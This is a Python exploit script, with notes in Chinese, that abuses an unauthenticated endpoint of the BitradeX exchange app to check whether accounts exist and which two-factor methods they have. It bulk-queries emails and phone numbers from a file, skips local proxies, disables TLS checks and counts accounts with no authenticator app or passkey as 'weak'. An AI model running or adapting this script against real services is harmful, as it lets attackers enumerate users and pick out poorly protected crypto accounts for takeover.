#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
BitradeX App 网关 /v1/user/fa/user-items 未授权查询任意用户 2FA 绑定状态
+ 账号存在性 oracle（code:0 = 存在 / code:1|303 = 不存在）

实测（task#728 / finding 1351，2026-11-13）：
  GET https://app.bitradex.mobi/v1/user/fa/user-items?email=xxx%40gmail.com   （无 Authorization）
  -> 200 {"code":0,"data":[{"type":"EMAIL","bind":1,"enable":1},
                           {"type":"MOBILE","bind":0,"enable":0},
                           {"type":"GA","bind":0,"enable":0},
                           {"type":"PASSKEY","bind":0,"enable":0}]}

注意：
  * 完全匿名，不需要 Bearer token / Cookie。
  * 不同账号返回不同组合，不是静态默认值；bind=0 即该项未绑定。
  * 账号不存在 -> {"code":1,"msg":"noUser","data":null}
                （部分批次返回 {"code":303,"msg":"用户不存在"}，语义相同）
  * 直连，不要走本地代理（requests trust_env=False / curl --noproxy '*'）。
  * 只读接口，不要改成绑定/重置类写接口。
"""
import argparse
import json
import sys
import time
import urllib.parse

import requests

BASE_DEFAULT = "https://app.bitradex.mobi"
PATH = "/v1/user/fa/user-items"

HEADERS = {
    "check_agent": "app_traffic",
    "device": "app",
    "lang": "en",
    "client-lang": "en",
    "Accept": "application/json",
    "User-Agent": ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) "
                   "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1"),
}

NOT_EXIST_CODES = {1, 303}


def make_session():
    s = requests.Session()
    s.trust_env = False          # 关键：不走系统代理，避免被本地 proxy MITM/拦截
    s.verify = False             # 目标链上可能有中间证书
    return s


def query(sess, base, key, value, timeout=15):
    """key in ('email','mobile')"""
    url = base.rstrip("/") + PATH
    params = {key: value}
    r = sess.get(url, params=params, headers=HEADERS, timeout=timeout)
    body = None
    try:
        body = r.json()
    except Exception:
        body = {"_raw": r.text[:500]}
    return r.status_code, body


def classify(status, body):
    """返回 (exists: True/False/None, detail)"""
    if status == 401:
        return None, "401 need auth (endpoint patched / wrong gateway?)"
    if status == 403:
        return None, "403 region/vpn gate (add client-ip / UA)"
    if status != 200:
        return None, "http %s" % status
    code = body.get("code")
    data = body.get("data")
    if code == 0 and isinstance(data, list) and data:
        flags = {}
        for item in data:
            t = item.get("type")
            flags[t] = "bind=%s/enable=%s" % (item.get("bind"), item.get("enable"))
        weak = []
        if data:
            for item in data:
                if item.get("type") in ("GA", "PASSKEY") and item.get("bind") in (0, "0"):
                    weak.append(item.get("type"))
        return True, {"flags": flags, "weak_no_%s" % "_".join(weak) if weak else "strong": True}
    if code in NOT_EXIST_CODES:
        return False, body.get("msg", "not exist")
    return None, body


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default=BASE_DEFAULT, help="app.bitradex.mobi / app.bitradex.ai")
    ap.add_argument("--email", action="append", default=[], help="单个邮箱，可重复")
    ap.add_argument("--mobile", action="append", default=[], help="单个手机号，可重复")
    ap.add_argument("--file", help="每行一个邮箱（或手机号，自动判断含 @）")
    ap.add_argument("--sleep", type=float, default=0.3, help="请求间隔秒，实测无限流但仍建议≥0.3")
    ap.add_argument("--out", default="fa_user_items.jsonl")
    args = ap.parse_args()

    targets = []
    for e in args.email:
        targets.append(("email", e.strip()))
    for m in args.mobile:
        targets.append(("mobile", m.strip()))
    if args.file:
        with open(args.file, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                v = line.strip()
                if not v:
                    continue
                targets.append(("email", v) if "@" in v else ("mobile", v))

    if not targets:
        print("用法: python bitradex_fa_user_items_unauth_2fa_enum.py --email a@b.com "
              "[--email x@y.com | --file emails.txt | --mobile 13712573238]")
        sys.exit(1)

    sess = make_session()
    exists = weak_ga = weak_passkey = 0
    out = open(args.out, "w", encoding="utf-8")

    for key, val in targets:
        try:
            status, body = query(sess, args.base, key, val)
            ok, detail = classify(status, body)
        except Exception as ex:
            ok, detail, status, body = None, "error: %s" % ex, -1, None

        rec = {"key": key, "value": val, "http": status,
               "exists": ok, "detail": detail, "raw": body}
        out.write(json.dumps(rec, ensure_ascii=False) + "\n")
        out.flush()

        if ok:
            exists += 1
            flags = detail.get("flags", {}) if isinstance(detail, dict) else {}
            if str(flags.get("GA", "")).startswith("bind=0"):
                weak_ga += 1
            if str(flags.get("PASSKEY", "")).startswith("bind=0"):
                weak_passkey += 1
            print("[+] EXISTS %-28s %s" % (val, flags))
        elif ok is False:
            print("[-] NOUSER %-28s %s" % (val, detail))
        else:
            print("[?] ERROR  %-28s %s" % (val, detail))

        time.sleep(args.sleep)

    out.close()
    print("\n合计 %d 条：存在 %d，其中 GA 未绑定 %d、PASSKEY 未绑定 %d -> %s"
          % (len(targets), exists, weak_ga, weak_passkey, args.out))


if __name__ == "__main__":
    main()